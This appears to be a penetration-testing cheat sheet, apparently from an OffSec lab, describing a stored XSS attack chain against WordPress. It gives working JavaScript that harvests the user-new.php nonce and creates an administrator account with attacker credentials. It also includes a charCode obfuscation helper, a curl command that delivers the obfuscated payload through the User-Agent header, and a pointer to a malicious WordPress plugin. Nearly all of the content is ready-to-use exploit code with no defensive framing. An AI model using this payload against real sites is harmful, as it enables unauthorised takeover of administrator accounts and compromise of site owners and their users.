---

## 🛡️ **Stored XSS → Admin Account Creation via CSRF/XHR Exploit**

---

### 🔹 **Objective:**

Exploit a stored XSS vulnerability to escalate privileges by programmatically creating an admin account using WordPress's `user-new.php` endpoint.

---

### 🧠 **1. XSS Payload (Header Injection)**

Inject this in a vulnerable input (e.g., comment, post title, HTTP header):

```html
<script>alert(42)</script>
```

✅ Confirms XSS is working

---

### 🧪 **2. XHR-Based Admin Account Creation (JS Exploit)**

#### 🧷 Phase 1: Extract CSRF nonce

```javascript
var ajaxRequest = new XMLHttpRequest();
var requestURL = "/wp-admin/user-new.php";
var nonceRegex = /ser" value="([^"]*?)"/g;
ajaxRequest.open("GET", requestURL, false);
ajaxRequest.send();
var nonceMatch = nonceRegex.exec(ajaxRequest.responseText);
var nonce = nonceMatch[1];
```

#### 🧷 Phase 2: Send POST request with attacker credentials

```javascript
var params = "action=createuser&_wpnonce_create-user=" + nonce +
  "&user_login=attacker&email=attacker@offsec.com&pass1=attackerpass&pass2=attackerpass&role=administrator";
ajaxRequest = new XMLHttpRequest();
ajaxRequest.open("POST", requestURL, true);
ajaxRequest.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
ajaxRequest.send(params);
```

✅ This bypasses CSRF protections by harvesting the nonce and performing the request as the admin.

---

### 🗜️ **3. JavaScript Minification / Obfuscation (Bytecode Encoding)**

#### JS Compressor:

```javascript
function encode_to_javascript(string) {
    var output = '';
    for (pos = 0; pos < string.length; pos++) {
        output += string.charCodeAt(pos);
        if (pos != string.length - 1) {
            output += ",";
        }
    }
    return output;
}

let encoded = encode_to_javascript('insert_minified_javascript');
console.log(encoded);
```

Used to transform JavaScript into `String.fromCharCode(...)` form.

---

### 💣 **4. Final Exploit via User-Agent Header**

Inject this in a tool like `curl`, Burp Suite, or during header fuzzing:

```bash
curl -i http://offsecwp \
--user-agent '<script>eval(String.fromCharCode(...obfuscated payload here...))</script>' \
--proxy 127.0.0.1:8080
```

✅ When an **admin** views a page reflecting this User-Agent (e.g., in access logs), the payload executes.

---

### 📌 Summary

|Step|Technique|
|---|---|
|Entry|XSS via HTTP header or input field|
|Escalation|CSRF with nonce stealing via XHR|
|Persistence|Admin account creation|
|Obfuscation|CharCode JS Encoding|
|Delivery|Curl / Proxy / Reflected Header|

---

Used https://github.com/wetw0rk/malicious-wordpress-plugin to pwn wordpress with malicious plugin
 